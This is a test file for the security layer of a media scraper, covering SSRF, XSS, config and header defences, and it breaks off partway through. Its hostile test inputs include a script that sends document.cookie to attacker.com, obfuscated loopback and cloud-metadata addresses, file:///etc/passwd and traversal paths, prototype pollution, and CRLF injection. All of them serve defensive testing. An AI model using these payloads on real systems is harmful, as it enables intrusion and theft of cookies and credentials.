import test from 'node:test';
import assert from 'node:assert/strict';
import { validateUrlForScraping, isDisallowedIp, normalizeIpAddress } from '../security/ssrfValidator.ts';
import { validateScraperConfig, validateGitHubUrl } from '../security/githubConfigValidator.ts';
import {
  sanitizeHtml,
  extractMediaFromHtml,
  discoverCrawlLinks,
  parseIsoDuration,
  normalizeCrawlUrl,
  detectMediaType,
  buildDirectMediaItem,
  extractMediaFilenameFromUrl,
  formatFileSize,
  isLikelyOnlinePlayerUrl,
  formatViewCount,
  derivePlayerThumbnail,
  isMp4VideoUrlOrFile,
  hasDownloadSymbolOrHint,
  extractCatalogContentItems,
  extractPageVisualMetadata,
  normalizeCategoryName,
  inferCategoryFromUrl,
  extractSiteCategories,
  classifyExtractedLink,
} from '../security/htmlSanitizer.ts';
import { categorizeMedia } from '../services/mediaCategorizer.ts';
import {
  sanitizeHeaderValue,
  parseContentDispositionFilename,
  isProbableDownloadResponse,
} from '../security/sandboxedFetcher.ts';
import { buildDownloadCheckSummary } from '../security/multiPageCrawler.ts';
import { sanitizeLogText } from '../security/securityLogger.ts';
import { ScraperRateLimiter } from '../security/rateLimiter.ts';
import { isSafeHttpUrl } from '../utils/safeUrl.ts';

// -------------------------------------------------------------
// Test Suite 1: IP Normalization & Obfuscation Decoding
// -------------------------------------------------------------
test('normalizeIpAddress correctly converts decimal, hex, and octal representations', () => {
  // Decimal 2130706433 is 127.0.0.1
  assert.equal(normalizeIpAddress('2130706433'), '127.0.0.1');

  // Hex 0x7f000001 is 127.0.0.1
  assert.equal(normalizeIpAddress('0x7f000001'), '127.0.0.1');

  // Octal mixed 0177.0.0.1 is 127.0.0.1
  assert.equal(normalizeIpAddress('0177.0.0.1'), '127.0.0.1');

  // Dotted decimal returns as is
  assert.equal(normalizeIpAddress('192.168.1.1'), '192.168.1.1');
});

// -------------------------------------------------------------
// Test Suite 2: Private, Loopback & Cloud Metadata IP Blocking
// -------------------------------------------------------------
test('isDisallowedIp blocks localhost and loopback IPv4/IPv6', () => {
  assert.equal(isDisallowedIp('127.0.0.1').blocked, true);
  assert.equal(isDisallowedIp('127.0.0.5').blocked, true);
  assert.equal(isDisallowedIp('::1').blocked, true);
  assert.equal(isDisallowedIp('0.0.0.0').blocked, true);
});

test('isDisallowedIp blocks RFC 1918 private IPv4 ranges', () => {
  // 10.0.0.0/8
  assert.equal(isDisallowedIp('10.0.0.1').blocked, true);
  assert.equal(isDisallowedIp('10.254.254.254').blocked, true);

  // 172.16.0.0/12
  assert.equal(isDisallowedIp('172.16.0.1').blocked, true);
  assert.equal(isDisallowedIp('172.31.255.255').blocked, true);
  assert.equal(isDisallowedIp('172.32.0.1').blocked, false); // Public

  // 192.168.0.0/16
  assert.equal(isDisallowedIp('192.168.1.1').blocked, true);
  assert.equal(isDisallowedIp('192.168.100.50').blocked, true);
});

test('isDisallowedIp blocks cloud metadata endpoints (169.254.169.254)', () => {
  const check = isDisallowedIp('169.254.169.254');
  assert.equal(check.blocked, true);
  assert.equal(check.code, 'METADATA_ENDPOINT_BLOCKED');
});

test('isDisallowedIp permits valid public IP addresses', () => {
  assert.equal(isDisallowedIp('8.8.8.8').blocked, false);
  assert.equal(isDisallowedIp('1.1.1.1').blocked, false);
  assert.equal(isDisallowedIp('142.250.190.46').blocked, false);
});

// -------------------------------------------------------------
// Test Suite 3: URL SSRF Validation
// -------------------------------------------------------------
test('validateUrlForScraping rejects non-HTTP/HTTPS protocols', async () => {
  const fileTest = await validateUrlForScraping('file:///etc/passwd');
  assert.equal(fileTest.isSafe, false);
  assert.equal(fileTest.errorCode, 'INVALID_PROTOCOL');

  const jsTest = await validateUrlForScraping('javascript:alert(1)');
  assert.equal(jsTest.isSafe, false);
  assert.equal(jsTest.errorCode, 'INVALID_PROTOCOL');
});

test('validateUrlForScraping blocks loopback and metadata hostnames', async () => {
  const localTest = await validateUrlForScraping('http://localhost:3000');
  assert.equal(localTest.isSafe, false);

  const metaTest = await validateUrlForScraping('http://metadata.google.internal/computeMetadata/v1/');
  assert.equal(metaTest.isSafe, false);
  assert.equal(metaTest.errorCode, 'METADATA_ENDPOINT_BLOCKED');
});

test('validateUrlForScraping blocks obfuscated decimal/hex IP URLs', async () => {
  const decimalTest = await validateUrlForScraping('http://2130706433/');
  assert.equal(decimalTest.isSafe, false);

  const hexTest = await validateUrlForScraping('http://0x7f000001/');
  assert.equal(hexTest.isSafe, false);
});

// -------------------------------------------------------------
// Test Suite 4: GitHub Config Security & Schema Validation
// -------------------------------------------------------------
test('validateGitHubUrl only allows valid GitHub repository or raw URLs', () => {
  const validRaw = validateGitHubUrl('https://raw.githubusercontent.com/owner/repo/main/scraper.json');
  assert.equal(validRaw.isValid, true);

  const validBlob = validateGitHubUrl('https://github.com/owner/repo/blob/main/scraper.json');
  assert.equal(validBlob.isValid, true);

  const invalidHost = validateGitHubUrl('https://evil-site.com/scraper.json');
  assert.equal(invalidHost.isValid, false);

  const traversal = validateGitHubUrl('https://github.com/owner/repo/blob/../../etc/passwd');
  assert.equal(traversal.isValid, false);
});

test('validateScraperConfig rejects arbitrary code execution patterns', () => {
  const maliciousConfig = JSON.stringify({
    name: 'AttackConfig',
    selectors: {
      videoSelector: 'video',
    },
    evil: "function() { process.exit(); }",
  });

  const result = validateScraperConfig(maliciousConfig);
  assert.equal(result.isValid, false);
  assert.ok(result.error?.includes('Security violation'));
});

test('validateScraperConfig rejects prototype pollution attempts', () => {
  const protoConfig = '{"name":"Pollute","__proto__":{"isAdmin":true},"selectors":{}}';
  const result = validateScraperConfig(protoConfig);
  assert.equal(result.isValid, false);
});

test('validateScraperConfig accepts clean valid schema and computes SHA-256', () => {
  const cleanConfig = JSON.stringify({
    name: 'CleanParser',
    version: '1.0.0',
    description: 'Safe media parser',
    selectors: {
      videoSelector: 'video, source',
      titleSelector: 'title',
    },
    rateLimit: 30,
    timeoutMs: 5000,
  });

  const result = validateScraperConfig(cleanConfig);
  assert.equal(result.isValid, true);
  assert.ok(result.checksum);
  assert.equal(result.checksum.length, 64); // SHA-256 hex string length
});

// -------------------------------------------------------------
// Test Suite 5: Safe HTML Sanitization & XSS Prevention
// -------------------------------------------------------------
test('sanitizeHtml strips script tags, style tags, and inline event handlers', () => {
  const dangerousHtml = `
    <div>
      <h1>Media Title</h1>
      <script>window.location = "http://attacker.com/?steal=" + document.cookie;</script>
      <video src="safe-video.mp4" onerror="alert(1)" onclick="steal()"></video>
      <a href="javascript:doEvil()">Click</a>
    </div>
  `;

  const clean = sanitizeHtml(dangerousHtml);
  assert.equal(clean.includes('<script>'), false);
  assert.equal(clean.includes('document.cookie'), false);
  assert.equal(clean.includes('onerror='), false);
  assert.equal(clean.includes('javascript:'), false);
  assert.ok(clean.includes('safe-video.mp4'));
});

test('extractMediaFromHtml extracts video tags and resolves relative URLs safely', () => {
  const html = `
    <html>
      <head><title>Blender Open Movie - Spring</title></head>
      <body>
        <video src="/media/spring_1080p.mp4" poster="/images/poster.jpg"></video>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://peach.blender.org/spring');
  assert.equal(items.length, 1);
  assert.equal(items[0].streamUrl, 'https://peach.blender.org/media/spring_1080p.mp4');
  assert.equal(items[0].thumbnail, 'https://peach.blender.org/images/poster.jpg');
  assert.equal(items[0].mediaType, 'video');
  assert.equal(items[0].verifiedSafe, true);
});

// -------------------------------------------------------------
// Test Suite 6: Automatic Media Categorization
// -------------------------------------------------------------
test('categorizeMedia sorts items into correct OTT categories', () => {
  assert.equal(categorizeMedia('Sintel Official Teaser Trailer', '', 120), 'Trailers & Teasers');
  assert.equal(categorizeMedia('Cyber Dreams Synthwave Ambient Track', '', 240, 'song.mp3'), 'Music & Audio');
  assert.equal(categorizeMedia('Tears of Steel Sci-Fi Cyberpunk VFX', '', 720), 'Action & Sci-Fi');
  assert.equal(categorizeMedia('Open Source Cloud Computing Documentary', '', 600), 'Documentaries & Tech');
  assert.equal(categorizeMedia('Quick Pyrotechnics Reel Clip', '', 15), 'Shorts & Clips');
  assert.equal(categorizeMedia('Big Buck Bunny Full Length Animated Feature', '', 600), 'Movies & Features');
});

// -------------------------------------------------------------
// Test Suite 7: Advanced Hardening Regression Tests
// -------------------------------------------------------------
test('isDisallowedIp blocks IPv4-mapped IPv6 hex, shorthand IPv4, and reserved ranges', () => {
  assert.equal(isDisallowedIp('::ffff:7f00:1').blocked, true);
  assert.equal(isDisallowedIp('::ffff:a9fe:a9fe').blocked, true);
  assert.equal(isDisallowedIp('::ffff:127.0.0.1').blocked, true);
  assert.equal(isDisallowedIp('64:ff9b::7f00:1').blocked, true);
  assert.equal(isDisallowedIp('2002:7f00:1::').blocked, true);
  assert.equal(isDisallowedIp('127.1').blocked, true);
  assert.equal(isDisallowedIp('198.18.0.1').blocked, true);
  assert.equal(isDisallowedIp('192.0.2.10').blocked, true);
});

test('validateUrlForScraping blocks IPv4-mapped IPv6 URLs and trailing-dot localhost', async () => {
  const mappedLoopback = await validateUrlForScraping('http://[::ffff:127.0.0.1]/admin');
  assert.equal(mappedLoopback.isSafe, false);

  const mappedMetadata = await validateUrlForScraping('http://[::ffff:169.254.169.254]/latest/meta-data/');
  assert.equal(mappedMetadata.isSafe, false);

  const trailingDot = await validateUrlForScraping('http://localhost.:3000/');
  assert.equal(trailingDot.isSafe, false);

  const azureMeta = await validateUrlForScraping('http://metadata.azure.com/metadata/instance');
  assert.equal(azureMeta.isSafe, false);
});

test('validateGitHubUrl rejects URL-encoded path traversal and embedded credentials', () => {
  const encodedTraversal = validateGitHubUrl('https://github.com/owner/repo/raw/main/%2e%2e/%2e%2e/secret.json');
  assert.equal(encodedTraversal.isValid, false);

  const credsUrl = validateGitHubUrl('https://user:pass@raw.githubusercontent.com/owner/repo/main/scraper.json');
  assert.equal(credsUrl.isValid, false);
});

test('extractMediaFromHtml rejects unsafe og:image/poster schemes and isolates iframes as external metadata only', () => {
  const html = `
    <html>
      <head>
        <title>Untrusted Page</title>
        <meta property="og:image" content="javascript:alert(1)" />
      </head>
      <body>
        <iframe src="https://evil.example/embed.html"></iframe>
        <video src="https://cdn.example.org/movie.mp4" poster="data:image/svg+xml,<svg onload=alert(1)>"></video>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://example.org/page');
  const video = items.find((i) => i.streamUrl === 'https://cdn.example.org/movie.mp4');
  assert.ok(video);
  assert.equal(video.thumbnail.includes('javascript:'), false);
  assert.equal(video.thumbnail.includes('data:image/svg'), false);

  const embed = items.find((i) => i.streamUrl === 'https://evil.example/embed.html');
  assert.ok(embed);
  assert.equal(embed.sourceKind, 'online-player');
  assert.equal(embed.playMode, 'external');
  assert.equal(embed.downloadAvailable, false);
  assert.equal(sanitizeHtml(html).toLowerCase().includes('<iframe'), false);
});

test('sanitizeHeaderValue and sanitizeLogText strip CRLF and redact query secrets', () => {
  const cleanUa = sanitizeHeaderValue('Agent/1.0\r\nX-Injected: evil', 'Fallback');
  assert.equal(cleanUa.includes('\r'), false);
  assert.equal(cleanUa.includes('\n'), false);
  assert.equal(cleanUa, 'Agent/1.0X-Injected: evil');

  const log = sanitizeLogText('https://example.com/v?token=supersecret&api_key=abc123&page=1\r\nFORGED');
  assert.equal(log.includes('supersecret'), false);
  assert.equal(log.includes('abc123'), false);
  assert.ok(log.includes('token=[REDACTED]'));
  assert.ok(log.includes('api_key=[REDACTED]'));
  assert.ok(log.includes('page=1'));
  assert.equal(log.includes('\r'), false);
  assert.equal(log.includes('\n'), false);
});

test('ScraperRateLimiter enforces request limit and caps bucket memory', () => {
  const limiter = new ScraperRateLimiter(2, 1);
  assert.equal(limiter.allowRequest('1.2.3.4').allowed, true);
  assert.equal(limiter.allowRequest('1.2.3.4').allowed, true);
  assert.equal(limiter.allowRequest('1.2.3.4').allowed, false);

  for (let i = 0; i < 1200; i++) {
    limiter.allowRequest(`10.0.${Math.floor(i / 256)}.${i % 256}`);
  }
  assert.ok(limiter.getBucketCount() <= 1000);
});

test('isSafeHttpUrl allows only HTTP and HTTPS URLs', () => {
  assert.equal(isSafeHttpUrl('https://peach.blender.org/video.mp4'), true);
  assert.equal(isSafeHttpUrl('http://example.com/audio.mp3'), true);
  assert.equal(isSafeHttpUrl('javascript:alert(1)'), false);
  assert.equal(isSafeHttpUrl('data:text/html,<script>alert(1)</script>'), false);
  assert.equal(isSafeHttpUrl('vbscript:msgbox(1)'), false);
  assert.equal(isSafeHttpUrl(''), false);
});

// -------------------------------------------------------------
// Test Suite 8: Multi-Page Link Discovery & Enhanced Extraction
// -------------------------------------------------------------
test('extractMediaFromHtml extracts JSON-LD VideoObject, .mov/.ogg videos, reversed meta tags, and anchor titles', () => {
  const html = `
    <html>
      <head>
        <title>Cinema Archive</title>
        <meta content="https://cdn.example.org/meta_movie.mp4" property="og:video:secure_url" />
        <script type="application/ld+json">
          {
            "@context": "https://schema.org",
            "@graph": [
              {
                "@type": "VideoObject",
                "name": "Galaxy Documentary",
                "description": "Deep space exploration",
                "contentUrl": "https://cdn.example.org/galaxy_1080p.mp4",
                "thumbnailUrl": "https://cdn.example.org/galaxy.jpg",
                "duration": "PT1H2M30S"
              },
              {
                "@type": "VideoObject",
                "name": "Bad Scheme Video",
                "contentUrl": "javascript:alert(1)"
              }
            ]
          }
        </script>
      </head>
      <body>
        <a href="/videos/trailer_1080p.mov">Official Trailer 1080p</a>
        <a href="/videos/trailer_720p.ogg">Download</a>
        <audio src="https://cdn.example.org/SoundHelix-Song-1.mp3"></audio>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://example.org/library');
  assert.equal(items.length, 5);

  const galaxy = items.find((i) => i.streamUrl.includes('galaxy_1080p.mp4'));
  assert.ok(galaxy);
  assert.equal(galaxy.title, 'Galaxy Documentary');
  assert.equal(galaxy.duration, 3750);
  assert.equal(galaxy.resolution, '1080p');

  const meta = items.find((i) => i.streamUrl.includes('meta_movie.mp4'));
  assert.ok(meta);

  const mov = items.find((i) => i.streamUrl.includes('trailer_1080p.mov'));
  assert.ok(mov);
  assert.equal(mov.title, 'Official Trailer 1080p');
  assert.equal(mov.format, 'mov');
  assert.equal(mov.mediaType, 'video');

  const oggVideo = items.find((i) => i.streamUrl.includes('trailer_720p.ogg'));
  assert.ok(oggVideo);
  assert.equal(oggVideo.mediaType, 'video');
  assert.equal(oggVideo.resolution, '720p');

  const song = items.find((i) => i.streamUrl.includes('SoundHelix-Song-1.mp3'));
  assert.ok(song);
  assert.equal(song.mediaType, 'audio');
  assert.equal(song.title, 'SoundHelix Song 1');
});

test('discoverCrawlLinks enforces same-origin, preserves exact trailing slashes, ignores comments/templates, and skips junk', () => {
  const html = `
    <html>
      <head>
        <base href="https://peach.blender.org/" />
        <link rel="next" href="/movies?sort=new&page=2&utm_source=test" />
      </head>
      <body>
        <!-- <a href="/commented-out-404/">Old Dead Page</a> -->
        <a href="/trailer-page/">Trailers</a>
        <a href="/download/">Downloads</a>
        <a href="/page/3/">3</a>
        <a href="/about/">About</a>
        <a href="/watch/\${videoId}">Template Link</a>
        <a href="/movie/undefined">Undefined Link</a>
        <a href="/login">Login</a>
        <a href="/assets/style.css">CSS</a>
        <a href="/videos/clip.mp4">Direct MP4</a>
        <a href="https://evil-external.com/page/2">External Site</a>
      </body>
    </html>
  `;

  const visited = new Set([normalizeCrawlUrl('https://peach.blender.org/')!]);
  const links = discoverCrawlLinks(html, 'https://peach.blender.org/', visited);

  assert.ok(links.paginationLinks.includes('https://peach.blender.org/movies?sort=new&page=2'));
  assert.ok(links.paginationLinks.includes('https://peach.blender.org/page/3/'));
  assert.ok(links.downloadLinks.includes('https://peach.blender.org/download/'));
  assert.ok(links.detailLinks.includes('https://peach.blender.org/trailer-page/'));
  assert.ok(links.otherLinks.includes('https://peach.blender.org/about/'));

  const allFound = [...links.paginationLinks, ...links.downloadLinks, ...links.detailLinks, ...links.otherLinks];
  assert.equal(allFound.some((u) => u.includes('commented-out-404')), false);
  assert.equal(allFound.some((u) => u.includes('videoId')), false);
  assert.equal(allFound.some((u) => u.includes('/undefined')), false);
  assert.equal(allFound.some((u) => u.includes('evil-external.com')), false);
  assert.equal(allFound.some((u) => u.includes('/login')), false);
  assert.equal(allFound.some((u) => u.includes('.css')), false);
  assert.equal(allFound.some((u) => u.includes('.mp4')), false);
});

test('parseIsoDuration and detectMediaType handle edge cases', () => {
  assert.equal(parseIsoDuration('PT95S'), 95);
  assert.equal(parseIsoDuration('PT12M30S'), 750);
  assert.equal(parseIsoDuration('PT2H0M5S'), 7205);
  assert.equal(parseIsoDuration('invalid'), 0);

  assert.equal(detectMediaType('https://x.org/trailer_1080p.ogg'), 'video');
  assert.equal(detectMediaType('https://x.org/song_track.ogg'), 'audio');
  assert.equal(detectMediaType('https://x.org/stream.m3u8'), 'video');
});

// -------------------------------------------------------------
// Test Suite 9: MP4 Download Links, Headers & Script URL Extraction
// -------------------------------------------------------------
test('extractMediaFromHtml detects query-param MP4 download links, download/type attributes, preload, and escaped script URLs', () => {
  const html = `
    <html>
      <head>
        <title>Video Download Page</title>
        <link rel="preload" as="video" href="https://cdn.example.org/preload/intro_720p.mp4" />
        <script>
          window.__PLAYER__ = {"file":"https:\\/\\/cdn.example.org\\/videos\\/feature_1080p.mp4\\u003ftoken\\u003dabc\\u0026sig\\u003d123"};
          const bad = "javascript:alert(1)";
        </script>
      </head>
      <body>
        <a href="/download?file=action_clip_1080p.mp4&token=xyz">Download MP4</a>
        <a href="/get/9991" download="Space_Documentary_720p.mp4">Download Now</a>
        <a href="/stream/4421" type="video/mp4">Watch HD Mirror</a>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://example.org/watch/1');

  const queryDl = items.find((i) => i.streamUrl.includes('action_clip_1080p.mp4'));
  assert.ok(queryDl, 'should extract query-param MP4 download link');
  assert.equal(queryDl.mediaType, 'video');
  assert.equal(queryDl.format, 'mp4');
  assert.equal(queryDl.resolution, '1080p');
  assert.equal(queryDl.sourceKind, 'download');
  assert.equal(queryDl.title, 'action clip 1080p');

  const attrDl = items.find((i) => i.streamUrl.endsWith('/get/9991'));
  assert.ok(attrDl, 'should extract extensionless href with download="*.mp4"');
  assert.equal(attrDl.format, 'mp4');
  assert.equal(attrDl.resolution, '720p');
  assert.equal(attrDl.sourceKind, 'download');
  assert.equal(attrDl.title, 'Space Documentary 720p');

  const typedDl = items.find((i) => i.streamUrl.endsWith('/stream/4421'));
  assert.ok(typedDl, 'should extract extensionless href with type="video/mp4"');
  assert.equal(typedDl.format, 'mp4');
  assert.equal(typedDl.title, 'Watch HD Mirror');

  const preload = items.find((i) => i.streamUrl.includes('intro_720p.mp4'));
  assert.ok(preload, 'should extract preload video link');

  const scriptMp4 = items.find((i) => i.streamUrl.includes('feature_1080p.mp4'));
  assert.ok(scriptMp4, 'should safely unescape and extract MP4 URL from inline script JSON');
  assert.equal(scriptMp4.streamUrl, 'https://cdn.example.org/videos/feature_1080p.mp4?token=abc&sig=123');
  assert.equal(scriptMp4.sourceKind, 'script');
  assert.equal(scriptMp4.resolution, '1080p');

  assert.equal(items.some((i) => i.streamUrl.startsWith('javascript:')), false);
});

test('parseContentDispositionFilename and buildDirectMediaItem handle octet-stream MP4 downloads safely', () => {
  assert.equal(
    parseContentDispositionFilename('attachment; filename="Movie_Final_1080p.mp4"'),
    'Movie_Final_1080p.mp4'
  );
  assert.equal(
    parseContentDispositionFilename("attachment; filename*=UTF-8''My%20Video%20720p.mp4"),
    'My Video 720p.mp4'
  );
  assert.equal(
    parseContentDispositionFilename('attachment; filename="../../etc/passwd.mp4"'),
    'passwd.mp4'
  );

  assert.equal(extractMediaFilenameFromUrl('https://site.com/dl?url=https%3A%2F%2Fcdn.net%2Ffilm_4k.mp4'), 'film_4k.mp4');
  assert.equal(formatFileSize(149_422_080), '142.5 MB');

  const item = buildDirectMediaItem(
    'https://cdn.example.org/get?id=555',
    'application/octet-stream',
    'Cool_Action_1080p.mp4',
    149_422_080
  );
  assert.ok(item);
  assert.equal(item.title, 'Cool Action 1080p');
  assert.equal(item.format, 'mp4');
  assert.equal(item.mediaType, 'video');
  assert.equal(item.resolution, '1080p');
  assert.equal(item.fileSizeFormatted, '142.5 MB');
  assert.equal(item.sourceKind, 'download');
});

// -------------------------------------------------------------
// Test Suite 10: Safe Online Player Links & Download Verification
// -------------------------------------------------------------
test('extractMediaFromHtml extracts safe online player URLs while blocking ad/tracker/unsafe iframes and sanitizeHtml still strips iframes', () => {
  const html = `
    <html>
      <head>
        <title>Watch Online Portal</title>
        <meta name="twitter:player" content="https://player.vimeo.com/video/123456789" />
        <script type="application/ld+json">
          {
            "@context": "https://schema.org",
            "@type": "VideoObject",
            "name": "Embedded Concert",
            "embedUrl": "https://www.youtube.com/embed/dQw4w9WgXcQ"
          }
        </script>
      </head>
      <body>
        <iframe src="https://stream.example.org/embed/episode-1" title="Episode 1 Player"></iframe>
        <iframe data-src="https://video.example.org/player/99" title="Lazy Player"></iframe>
        <iframe src="https://googleads.g.doubleclick.net/pagead/ads"></iframe>
        <iframe src="https://www.google.com/recaptcha/api2/anchor"></iframe>
        <iframe src="https://tpc.googlesyndication.com/safeframe/1.html"></iframe>
        <iframe src="javascript:alert(1)"></iframe>
        <iframe src="data:text/html,<script>alert(1)</script>"></iframe>
      </body>
    </html>
  `;

  // sanitizeHtml MUST still strip every iframe completely
  const cleaned = sanitizeHtml(html);
  assert.equal(cleaned.toLowerCase().includes('<iframe'), false);

  const items = extractMediaFromHtml(html, 'https://example.org/watch/ep1');

  const vimeo = items.find((i) => i.streamUrl === 'https://player.vimeo.com/video/123456789');
  assert.ok(vimeo, 'should extract twitter:player online player URL');
  assert.equal(vimeo.playMode, 'external');
  assert.equal(vimeo.sourceKind, 'online-player');
  assert.equal(vimeo.downloadAvailable, false);

  const yt = items.find((i) => i.streamUrl === 'https://www.youtube.com/embed/dQw4w9WgXcQ');
  assert.ok(yt, 'should extract JSON-LD embedUrl online player URL');
  assert.equal(yt.playMode, 'external');
  assert.equal(yt.sourceKind, 'online-player');
  assert.equal(yt.title, 'Embedded Concert');

  const embed1 = items.find((i) => i.streamUrl === 'https://stream.example.org/embed/episode-1');
  assert.ok(embed1, 'should extract valid iframe embed URL as metadata');
  assert.equal(embed1.playMode, 'external');

  const lazy = items.find((i) => i.streamUrl === 'https://video.example.org/player/99');
  assert.ok(lazy, 'should extract data-src player iframe URL as metadata');

  // Verify blocked ad/tracker/captcha and unsafe schemes never appear
  assert.equal(items.some((i) => i.streamUrl.includes('doubleclick')), false);
  assert.equal(items.some((i) => i.streamUrl.includes('recaptcha')), false);
  assert.equal(items.some((i) => i.streamUrl.includes('googlesyndication')), false);
  assert.equal(items.some((i) => i.streamUrl.startsWith('javascript:')), false);
  assert.equal(items.some((i) => i.streamUrl.startsWith('data:')), false);

  assert.equal(isLikelyOnlinePlayerUrl('https://player.example.org/embed/1'), true);
  assert.equal(isLikelyOnlinePlayerUrl('https://googleads.g.doubleclick.net/ad'), false);
  assert.equal(isLikelyOnlinePlayerUrl('javascript:alert(1)'), false);
});

test('isProbableDownloadResponse and buildDownloadCheckSummary classify downloads vs online players accurately', () => {
  assert.equal(isProbableDownloadResponse(200, 'video/mp4', '', 'https://cdn.example.org/v'), true);
  assert.equal(isProbableDownloadResponse(200, 'application/octet-stream', 'movie.mp4', 'https://cdn.example.org/get'), true);
  assert.equal(isProbableDownloadResponse(200, 'text/html; charset=utf-8', '', 'https://example.org/download'), false);
  assert.equal(isProbableDownloadResponse(404, 'video/mp4', 'movie.mp4', 'https://cdn.example.org/movie.mp4'), false);

  const baseSecurity = {
    ssrfClean: true,
    noXss: true,
    validProtocol: true,
    mimeVerified: true,
  };

  const onlineOnlySummary = buildDownloadCheckSummary([
    {
      id: 'p1',
      title: 'Online Stream',
      description: '',
      category: 'Movies & Features',
      thumbnail: '',
      streamUrl: 'https://player.vimeo.com/video/1',
      mediaType: 'video',
      format: 'player',
      duration: 0,
      durationFormatted: 'STREAM',
      sourceUrl: 'https://example.org',
      sourceKind: 'online-player',
      playMode: 'external',
      downloadAvailable: false,
      verificationStatus: 'html-page',
      verifiedSafe: true,
      tags: [],
      extractedAt: '',
      securityChecks: { ...baseSecurity, mimeVerified: false },
    },
  ]);
  assert.equal(onlineOnlySummary.hasDownloadLinks, false);
  assert.equal(onlineOnlySummary.verifiedDownloadFiles, 0);
  assert.equal(onlineOnlySummary.onlinePlayerCount, 1);

  const withDownloadSummary = buildDownloadCheckSummary([
    {
      id: 'd1',
      title: 'Verified MP4',
      description: '',
      category: 'Movies & Features',
      thumbnail: '',
      streamUrl: 'https://cdn.example.org/movie.mp4',
      mediaType: 'video',
      format: 'mp4',
      duration: 0,
      durationFormatted: 'MP4',
      sourceUrl: 'https://example.org',
      sourceKind: 'download',
      playMode: 'direct',
      downloadAvailable: true,
      verificationStatus: 'verified',
      verifiedSafe: true,
      tags: [],
      extractedAt: '',
      securityChecks: baseSecurity,
    },
  ]);
  assert.equal(withDownloadSummary.hasDownloadLinks, true);
  assert.equal(withDownloadSummary.verifiedDownloadFiles, 1);
  assert.equal(withDownloadSummary.directStreamCount, 1);
});

// -------------------------------------------------------------
// Test Suite 11: Streaming Video Metadata (Name, Preview, Desc, Creator, Views, Date, HLS)
// -------------------------------------------------------------
test('extractMediaFromHtml extracts full streaming metadata from JSON-LD, __NEXT_DATA__, Microdata, and derives YouTube thumbnails', () => {
  const html = `
    <html>
      <head>
        <title>StreamFlix Portal</title>
        <script type="application/ld+json">
          {
            "@context": "https://schema.org",
            "@type": "VideoObject",
            "name": "Chennai Nightlapse 4K",
            "description": "Cinematic aerial night tour of Chennai city.",
            "contentUrl": "https://cdn.streamflix.example/streams/chennai/master.m3u8",
            "thumbnailUrl": { "@type": "ImageObject", "url": "https://cdn.streamflix.example/thumbs/chennai.jpg" },
            "duration": "PT4M25S",
            "uploadDate": "2026-11-15T10:30:00Z",
            "width": 3840,
            "height": 2160,
            "author": { "@type": "Person", "name": "Tamil Aero" },
            "interactionStatistic": { "@type": "InteractionCounter", "userInteractionCount": 1450000 },
            "keywords": "Chennai, 4K, Drone"
          }
        </script>
        <script id="__NEXT_DATA__" type="application/json">
          {
            "props": {
              "pageProps": {
                "videos": [
                  {
                    "title": "Ocean Documentary Episode 1",
                    "description": "Exploring deep coral reefs.",
                    "hlsUrl": "https://cdn.streamflix.example/hls/ocean_ep1/index.m3u8",
                    "poster": "https://cdn.streamflix.example/thumbs/ocean.webp",
                    "duration": 1820,
                    "channel": "BluePlanet",
                    "quality": "1080p",
                    "publishedAt": "2026-12-01",
                    "views": 84200
                  }
                ]
              }
            }
          }
        </script>
      </head>
      <body>
        <div itemscope itemtype="http://schema.org/VideoObject">
          <meta itemprop="name" content="Mountain Ride" />
          <meta itemprop="description" content="Scenic western ghats bike ride." />
          <meta itemprop="contentUrl" content="https://cdn.streamflix.example/videos/ghats_720p.mp4" />
          <meta itemprop="thumbnailUrl" content="https://cdn.streamflix.example/thumbs/ghats.jpg" />
          <meta itemprop="duration" content="06:12" />
          <meta itemprop="uploadDate" content="2026-10-20" />
        </div>
        <iframe src="https://www.youtube.com/embed/dQw4w9WgXcQ" title="Featured Music Video"></iframe>
      </body>
    </html>
  `;

  const items = extractMediaFromHtml(html, 'https://streamflix.example/watch');

  const chennai = items.find((i) => i.streamUrl.includes('chennai/master.m3u8'));
  assert.ok(chennai, 'should extract JSON-LD HLS stream');
  assert.equal(chennai.title, 'Chennai Nightlapse 4K');
  assert.equal(chennai.description, 'Cinematic aerial night tour of Chennai city.');
  assert.equal(chennai.thumbnail, 'https://cdn.streamflix.example/thumbs/chennai.jpg');
  assert.equal(chennai.format, 'hls');
  assert.equal(chennai.duration, 265);
  assert.equal(chennai.durationFormatted, '4:25');
  assert.equal(chennai.resolution, '4K');
  assert.equal(chennai.artistOrCreator, 'Tamil Aero');
  assert.equal(chennai.uploadDate, '2026-11-15');
  assert.equal(chennai.views, '1.4M views');
  assert.deepEqual(chennai.keywords, ['Chennai', '4K', 'Drone']);

  const ocean = items.find((i) => i.streamUrl.includes('ocean_ep1/index.m3u8'));
  assert.ok(ocean, 'should extract __NEXT_DATA__ HLS stream with metadata');
  assert.equal(ocean.title, 'Ocean Documentary Episode 1');
  assert.equal(ocean.description, 'Exploring deep coral reefs.');
  assert.equal(ocean.thumbnail, 'https://cdn.streamflix.example/thumbs/ocean.webp');
  assert.equal(ocean.duration, 1820);
  assert.equal(ocean.artistOrCreator, 'BluePlanet');
  assert.equal(ocean.views, '84.2K views');
  assert.equal(ocean.uploadDate, '2026-12-01');
  assert.equal(ocean.format, 'hls');

  const ghats = items.find((i) => i.streamUrl.includes('ghats_720p.mp4'));
  assert.ok(ghats, 'should extract Microdata streaming video');
  assert.equal(ghats.title, 'Mountain Ride');
  assert.equal(ghats.thumbnail, 'https://cdn.streamflix.example/thumbs/ghats.jpg');
  assert.equal(ghats.duration, 372);
  assert.equal(ghats.uploadDate, '2026-10-20');

  const yt = items.find((i) => i.streamUrl.includes('youtube.com/embed/dQw4w9WgXcQ'));
  assert.ok(yt, 'should extract YouTube embed player');
  assert.equal(yt.thumbnail, 'https://i.ytimg.com/vi/dQw4w9WgXcQ/hqdefault.jpg');

  assert.equal(formatViewCount(1200), '1.2K views');
  assert.equal(derivePlayerThumbnail('https://youtu.be/dQw4w9WgXcQ'), 'https://i.ytimg.com/vi/dQw4w9WgXcQ/hqdefault.jpg');
});

// -------------------------------------------------------------
// Test Suite 12: MP4-Only Filter, Download Symbols & Catalog Preview Titles
// -------------------------------------------------------------
test('isMp4VideoUrlOrFile strictly allows only MP4 video files and rejects other formats', () => {
  assert.equal(isMp4VideoUrlOrFile('https://cdn.example.org/movie.mp4'), true);
